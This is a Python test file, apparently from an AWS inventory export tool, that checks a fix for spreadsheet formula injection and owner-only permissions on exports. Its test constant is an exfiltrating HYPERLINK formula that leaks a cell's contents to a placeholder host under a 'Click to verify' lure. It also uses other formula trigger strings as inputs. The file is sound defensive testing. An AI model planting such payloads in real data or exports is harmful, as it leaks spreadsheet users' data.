#!/usr/bin/env python3
"""
Issue #320: text from AWS must never be written as a live spreadsheet formula,
and export files must be owner-only.

Covers:
- neutralize_csv_value / neutralize_csv_frame (OWASP CSV-injection guard)
- neutralize_formula_cells on openpyxl worksheets
- save_dataframe_to_excel / save_multiple_dataframes_to_excel, xlsx and CSV
- file permissions on saved exports and the umask helper
- an EC2 exporter row with a hostile Name tag, end to end through the save helper
"""

import logging
import os
import stat
import sys
from pathlib import Path

import pandas as pd
import pytest
from openpyxl import Workbook, load_workbook

sys.path.insert(0, str(Path(__file__).parent.parent))
import utils  # noqa: E402

HYPERLINK = '=HYPERLINK("https://example.invalid/?d="&A2,"Click to verify")'
POSIX = os.name == "posix"


@pytest.fixture
def out_dir(tmp_path, monkeypatch):
    """Send every save into a temp folder, local delivery, no manifest."""
    monkeypatch.delenv("STRATUSSCAN_RUN_MANIFEST", raising=False)
    monkeypatch.setattr(utils, "logger", logging.getLogger("test-320"), raising=False)
    monkeypatch.setattr(utils, "get_output_dir", lambda: tmp_path)
    monkeypatch.setattr(utils, "get_output_filepath", lambda name: tmp_path / name)
    monkeypatch.setattr(utils, "deliver_output", lambda p: p)
    return tmp_path


def _use_format(monkeypatch, fmt):
    real = utils.config_value

    def fake(key, default=None, section=None):
        if key == "format" and section == "output_settings":
            return fmt
        return real(key, default, section)

    monkeypatch.setattr(utils, "config_value", fake)


def _hostile_frame():
    return pd.DataFrame({
        "Name": [HYPERLINK, "=prod", "+1+cmd", "-2+3", "@SUM(1)", "plain", "\tTab", "\rCR"],
        "Count": [1, -1, 2, 3, 4, 5, 6, 7],
        "Text Number": ["-1", "+3.5", "-", "+", "1e5", "", None, "x"],
    })


# ---------------------------------------------------------------------------
# CSV value guard
# ---------------------------------------------------------------------------

class TestNeutralizeCsvValue:
    @pytest.mark.parametrize("value", [HYPERLINK, "=prod", "+1+cmd", "-2+3", "@SUM(1)", "\tx", "\rx"])
    def test_trigger_strings_are_prefixed(self, value):
        assert utils.neutralize_csv_value(value) == "'" + value

    @pytest.mark.parametrize("value", ["plain", "", "a=b", "-1", "+3.5", "-0.25e-3", ".5", "-", "+"])
    def test_safe_strings_are_unchanged(self, value):
        assert utils.neutralize_csv_value(value) == value

    @pytest.mark.parametrize("value", [-1, 0, 2.5, None, True])
    def test_non_strings_are_unchanged(self, value):
        assert utils.neutralize_csv_value(value) is value

    def test_frame_copy_leaves_numeric_columns_and_original_alone(self):
        df = _hostile_frame()
        out = utils.neutralize_csv_frame(df)
        assert out["Name"].tolist()[:5] == ["'" + v for v in df["Name"].tolist()[:5]]
        assert out["Name"].iloc[5] == "plain"
        assert out["Count"].tolist() == df["Count"].tolist()
        assert out["Text Number"].tolist()[:6] == ["-1", "+3.5", "-", "+", "1e5", ""]
        assert df["Name"].iloc[0] == HYPERLINK  # input not mutated

    def test_column_names_are_guarded(self):
        out = utils.neutralize_csv_frame(pd.DataFrame({"=evil": [1], "ok": [2]}))
        assert list(out.columns) == ["'=evil", "ok"]


# ---------------------------------------------------------------------------
# openpyxl worksheet guard
# ---------------------------------------------------------------------------

class TestNeutralizeFormulaCells:
    def test_formula_cells_become_text_with_value_unchanged(self, tmp_path):
        wb = Workbook()
        ws = wb.active
        ws["A1"] = HYPERLINK
        ws["A2"] = "plain"
        ws["A3"] = 5
        assert ws["A1"].data_type == "f"

        assert utils.neutralize_formula_cells(ws) == 1
        path = tmp_path / "x.xlsx"
        wb.save(path)

        ws2 = load_workbook(path).active
        assert ws2["A1"].data_type == "s"
        assert ws2["A1"].value == HYPERLINK
        assert ws2["A2"].value == "plain"
        assert ws2["A3"].value == 5

    def test_reloaded_text_cell_stays_text_after_resave(self, tmp_path):
        """iam_export reloads a saved workbook to color cells, then saves again."""
        wb = Workbook()
        wb.active["A1"] = HYPERLINK
        utils.neutralize_formula_cells(wb.active)
        path = tmp_path / "x.xlsx"
        wb.save(path)

        wb2 = load_workbook(path)
        wb2.save(path)
        assert load_workbook(path).active["A1"].data_type == "s"


# ---------------------------------------------------------------------------
# Save helpers
# ---------------------------------------------------------------------------

def _all_cells(path):
    wb = load_workbook(path)
    return [c for ws in wb.worksheets for row in ws.iter_rows() for c in row]


class TestSaveHelpersXlsx:
    @pytest.mark.parametrize("auto_adjust", [True, False])
    def test_single_sheet_has_no_formula_cells(self, out_dir, monkeypatch, auto_adjust):
        _use_format(monkeypatch, "xlsx")
        df = _hostile_frame()
        path = utils.save_dataframe_to_excel(df, "t.xlsx", auto_adjust_columns=auto_adjust)

        cells = _all_cells(path)
        assert not [c.coordinate for c in cells if c.data_type == "f"]
        ws = load_workbook(path).active
        assert ws["A2"].value == HYPERLINK  # stored value unchanged
        assert ws["A3"].value == "=prod"
        assert ws["B3"].value == -1  # numbers stay numbers

    def test_multi_sheet_has_no_formula_cells(self, out_dir, monkeypatch):
        _use_format(monkeypatch, "xlsx")
        path = utils.save_multiple_dataframes_to_excel(
            {"One": _hostile_frame(), "Two": pd.DataFrame({"=Header": ["=1+1"]})}, "m.xlsx"
        )
        cells = _all_cells(path)
        assert cells and not [c.coordinate for c in cells if c.data_type == "f"]
        assert load_workbook(path)["Two"]["A1"].value == "=Header"

    def test_ordinary_values_are_unchanged(self, out_dir, monkeypatch):
        _use_format(monkeypatch, "xlsx")
        df = pd.DataFrame({"A": ["web-1", "a=b"], "B": [1.5, -2]})
        path = utils.save_dataframe_to_excel(df, "o.xlsx")
        ws = load_workbook(path).active
        assert [ws["A2"].value, ws["A3"].value, ws["B2"].value, ws["B3"].value] == ["web-1", "a=b", 1.5, -2]


class TestSaveHelpersCsv:
    def test_single_csv_is_guarded(self, out_dir, monkeypatch):
        _use_format(monkeypatch, "csv")
        path = utils.save_dataframe_to_excel(_hostile_frame(), "t.xlsx")
        assert path.endswith(".csv")
        back = pd.read_csv(path, dtype=str, keep_default_na=False)
        assert back["Name"].iloc[0] == "'" + HYPERLINK
        assert back["Name"].iloc[5] == "plain"
        assert back["Count"].iloc[1] == "-1"
        assert back["Text Number"].iloc[0] == "-1"

    def test_multi_csv_is_guarded(self, out_dir, monkeypatch):
        _use_format(monkeypatch, "csv")
        first = utils.save_multiple_dataframes_to_excel({"Sheet A": _hostile_frame()}, "m.xlsx")
        back = pd.read_csv(first, dtype=str, keep_default_na=False)
        assert back["Name"].iloc[1] == "'=prod"


# ---------------------------------------------------------------------------
# Permissions
# ---------------------------------------------------------------------------

@pytest.mark.skipif(not POSIX, reason="POSIX permissions only")
class TestPermissions:
    @pytest.mark.parametrize("fmt", ["xlsx", "csv"])
    def test_single_export_is_owner_only(self, out_dir, monkeypatch, fmt):
        _use_format(monkeypatch, fmt)
        old = os.umask(0o022)  # a permissive umask must not leak through
        try:
            path = utils.save_dataframe_to_excel(pd.DataFrame({"A": [1]}), "p.xlsx")
        finally:
            os.umask(old)
        assert stat.S_IMODE(os.stat(path).st_mode) == 0o600

    @pytest.mark.parametrize("fmt", ["xlsx", "csv"])
    def test_multi_export_is_owner_only(self, out_dir, monkeypatch, fmt):
        _use_format(monkeypatch, fmt)
        old = os.umask(0o022)
        try:
            path = utils.save_multiple_dataframes_to_excel({"A": pd.DataFrame({"A": [1]})}, "p.xlsx")
        finally:
            os.umask(old)
        assert stat.S_IMODE(os.stat(path).st_mode) == 0o600

    def test_umask_helper_sets_077(self):
        old = os.umask(0o022)
        try:
            utils.restrict_new_file_permissions()
            assert os.umask(0o022) == 0o077
        finally:
            os.umask(old)

    def test_secure_output_file_never_raises(self, tmp_path):
        utils.secure_output_file(tmp_path / "missing.xlsx")


# ---------------------------------------------------------------------------
# End to end: hostile EC2 Name tag
# ---------------------------------------------------------------------------

class TestEc2HostileTag:
    def test_name_tag_formula_is_text_in_workbook(self, out_dir, monkeypatch):
        boto3 = pytest.importorskip("boto3")
        moto = pytest.importorskip("moto")
        for k in ("AWS_ACCESS_KEY_ID", "AWS_SECRET_ACCESS_KEY", "AWS_SESSION_TOKEN"):
            monkeypatch.setenv(k, "testing")
        monkeypatch.setenv("AWS_DEFAULT_REGION", "us-east-1")
        _use_format(monkeypatch, "xlsx")
        sys.path.insert(0, str(Path(__file__).parent.parent / "scripts"))
        import ec2_export

        with moto.mock_aws():
            ec2 = boto3.client("ec2", region_name="us-east-1")
            ec2.run_instances(
                ImageId="ami-12345678", MinCount=1, MaxCount=1, InstanceType="t3.micro",
                TagSpecifications=[{"ResourceType": "instance",
                                    "Tags": [{"Key": "Name", "Value": HYPERLINK}]}],
            )
            rows = ec2_export.get_instance_data("us-east-1")

        df = pd.DataFrame(rows)
        assert HYPERLINK in df.astype(str).values  # the tag really reached the data
        path = utils.save_dataframe_to_excel(df, "ec2.xlsx", prepare=True)
        cells = _all_cells(path)
        hits = [c for c in cells if c.value == HYPERLINK]
        assert hits and all(c.data_type == "s" for c in hits)
        assert not [c for c in cells if c.data_type == "f"]


class TestColumnWidthWithMissingValues:
    def test_column_with_none_still_saves(self, out_dir, monkeypatch):
        """On pandas 3, astype(str) keeps NaN as float; the width step used to crash the save."""
        _use_format(monkeypatch, "xlsx")
        df = pd.DataFrame({"A": ["x", None, float("nan")], "B": [1, 2, 3]})
        assert utils.save_dataframe_to_excel(df, "nan.xlsx") is not None


class TestFailedSaveLeavesNothing:
    @pytest.mark.parametrize("multi", [False, True])
    def test_raise_after_write_removes_the_file(self, out_dir, monkeypatch, multi):
        """ExcelWriter saves on exit even when the block raises; the partial file must go."""
        _use_format(monkeypatch, "xlsx")

        def boom(*a, **k):
            raise RuntimeError("width step failed")

        monkeypatch.setattr(utils, "_adjust_column_widths", boom)
        df = pd.DataFrame({"A": [HYPERLINK]})
        if multi:
            result = utils.save_multiple_dataframes_to_excel({"S": df}, "f.xlsx")
        else:
            result = utils.save_dataframe_to_excel(df, "f.xlsx")
        assert result is None
        assert not (out_dir / "f.xlsx").exists()


@pytest.mark.skipif(not POSIX, reason="POSIX permissions only")
class TestFolderPermissions:
    def test_default_output_dir_is_tightened_even_if_it_existed(self, tmp_path, monkeypatch):
        root = tmp_path / "root"
        (root / "output").mkdir(parents=True)
        os.chmod(root / "output", 0o755)
        monkeypatch.setattr(utils, "_SCRIPT_ARGS", None)
        monkeypatch.setattr(utils, "get_stratusscan_root", lambda: root)
        out = utils.get_output_dir()
        assert stat.S_IMODE(os.stat(out).st_mode) == 0o700

    def test_existing_custom_output_dir_is_left_alone(self, tmp_path, monkeypatch):
        mine = tmp_path / "mine"
        mine.mkdir()
        os.chmod(mine, 0o755)

        class Args:
            output_dir = str(mine)

        monkeypatch.setattr(utils, "_SCRIPT_ARGS", Args())
        utils.get_output_dir()
        assert stat.S_IMODE(os.stat(mine).st_mode) == 0o755

    def test_new_custom_output_dir_is_owner_only(self, tmp_path, monkeypatch):
        new = tmp_path / "new-out"

        class Args:
            output_dir = str(new)

        monkeypatch.setattr(utils, "_SCRIPT_ARGS", Args())
        utils.get_output_dir()
        assert stat.S_IMODE(os.stat(new).st_mode) == 0o700

    def test_chmod_failure_is_a_visible_warning(self, tmp_path, caplog):
        with caplog.at_level(logging.WARNING, logger="stratusscan"):
            utils.secure_output_file(tmp_path / "missing.xlsx")
        assert "Could not restrict permissions" in caplog.text
